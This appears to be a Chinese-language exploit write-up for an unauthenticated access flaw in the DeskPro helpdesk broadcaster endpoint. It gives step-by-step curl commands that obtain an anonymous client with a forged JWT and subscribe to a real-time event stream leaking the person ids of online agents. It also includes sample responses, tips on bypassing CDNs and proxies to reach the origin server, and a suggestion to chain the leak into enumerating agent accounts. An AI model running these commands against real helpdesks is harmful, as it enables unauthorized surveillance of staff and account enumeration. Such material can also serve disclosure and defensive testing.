# DeskPro broadcaster 未授权签发客户端 + SSE 实时事件泄露（坐席在线状态）

## 结论
`/sys/services/broadcaster` 未对匿名请求做有效鉴权：
1. `POST /connect` 对任意 `jwt`（含伪造随机串）返回 200，签发有效 `clientId` + `auth`，`userId=null`；
2. 凭该凭据可匿名连 `GET /{clientId}--{auth}/events`，稳定收到真实实时事件；
3. `POST /{clientId}--{auth}/join` 订阅工单级频道仍需服务端签发 `BroadcastChannelToken`，伪造无效（`joined:[]`）。

影响：未授权实时事件订阅 + 在线坐席 person id / 在线状态泄露；不构成工单内容读取、后台或服务器权限。

## 前置条件
- 目标为 DeskPro 帮助台（前台 `/en-US/`、坐席端 `/agent/`）。
- `/sys/services/broadcaster/connect` 路由存在（未修复实例）。
- 443 可达，且能落到真实源站（DNS 常被 CDN/泛解析 → `--resolve` 钉 IP，SNI/Host 仍用业务域名）。
- 不需要任何 Cookie / Authorization / 账号。

## Step 1 —— 签发匿名 broadcaster 客户端（伪造 jwt 不被校验）

```bash
BC=https://support.example.com
IP=<真实源站IP>

curl -sk --noproxy '*' --resolve support.example.com:443:$IP \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -d '{"jwt":"zzq53679faketoken","reconnectClient":null,"lastEventId":null}' \
  "$BC/sys/services/broadcaster/connect"
```

实测响应（HTTP/1.1 200 OK，`Content-Type: application/json`，302B）：

```json
{"ok":true,
 "clientId":"a32abe21-8116-429e-abe4-3daa79f1bb6a",
 "auth":"<REDACTED>",
 "clientUri":"https://support.example.com/sys/services/broadcaster/a32abe21-...--<REDACTED>",
 "userId":null,
 "userInfo":null,
 "channels":[]}
```
并附带 `Set-Cookie: app_bc_device_ident=...`。

判据：`ok:true` + 拿到 `clientId`/`auth`，且 `userId` 为 `null` —— 说明服务端没有校验传入的 jwt，直接按匿名身份签发。

## Step 2 —— 匿名订阅 SSE，收真实实时事件

```bash
curl -sk --noproxy '*' -N --resolve support.example.com:443:$IP \
  -H 'Accept: text/event-stream' \
  "$BC/sys/services/broadcaster/<clientId>--<auth>/events?clientId=<clientId>&auth=<auth>"
```

实测（HTTP/1.1 200 OK，`Content-Type: text/event-stream; charset=utf-8`，9 秒收 738B）：

```
event: internal:connect-okay
retry: 3000
id: 1559961
data: {"maxTime":50}

event: internal:beat
data: {"beatInterval":10,"timeRemaining":50,"buildId":"39634121300","channelIds":["internal:<clientId>"]}

event: internal:taskrouter-worker:did-poll
data: []

event: deskpro:message
data: {"data":{"online":[2,13,14]},"channelId":"agent-interface","eventType":"agent-online-status"}
```

判据：出现 `event: deskpro:message` 且 `channelId=agent-interface`、`eventType=agent-online-status` —— `online` 数组即当前在线坐席的 person id 列表，还会随坐席上下线持续推送变化。读到 10~30 秒即可断开，不要长挂。

## Step 3 —— 负控：订阅工单级频道（证明确实越不过去）

```bash
curl -sk --noproxy '*' --resolve support.example.com:443:$IP \
  -H 'Content-Type: application/json' \
  -d '{"channels":["ticket:1"]}' \
  "$BC/sys/services/broadcaster/<clientId>--<auth>/join"
```

实测两种载荷（`{"channels":["ticket:1"]}` 与伪造 token `{"channels":["zzq53679faketoken"]}`）均为：

```
HTTP/1.1 200 OK

{"ok":true,"joined":[]}
```

说明普通 channel 名与伪造 `BroadcastChannelToken` 都不被接受，未加入任何频道。该 token 由服务端 GraphQL subscription 签发（匿名 401），因此本漏洞到此为止：拿到的是广播频道的实时事件，不是工单/会话数据。

## 失败排查
| 现象 | 原因 / 处置 |
|---|---|
| 返回 HTML 或非 JSON | 打到 CDN 默认站或本机代理拦截页 → `--resolve` 钉源站、`--noproxy '*'`、requests `trust_env=False`，必要时 bind 物理网卡绕 TUN |
| `/connect` 返回 401/403 / `{"ok":false}` | 该实例已修鉴权，或 broadcaster 路由被前置网关拦截 |
| 200 但只有 `internal:*` 事件 | 已建连但未加入业务频道（正常）；若长时间无 `deskpro:message`，可能是当时无坐席在线 |
| 长时间无输出 | SSE 要 `-N` 关缓冲；Windows 用 `curl.exe`，避免管道缓冲 |

## 影响边界
- 可做：匿名建立合法实时客户端、接收广播频道（`agent-interface`）实时事件、持续监控坐席在线 person id。
- 不可做：订阅 `ticket:*` / `agent:*` 频道（需服务端签发 `BroadcastChannelToken`），读取工单内容、会话数据，获取后台/服务器权限。
- person id 可与同目标的 DeskPro 其他未授权接口（如 `/agent-api/*` 的 person 存在性 oracle）交叉，用于坐席账号枚举。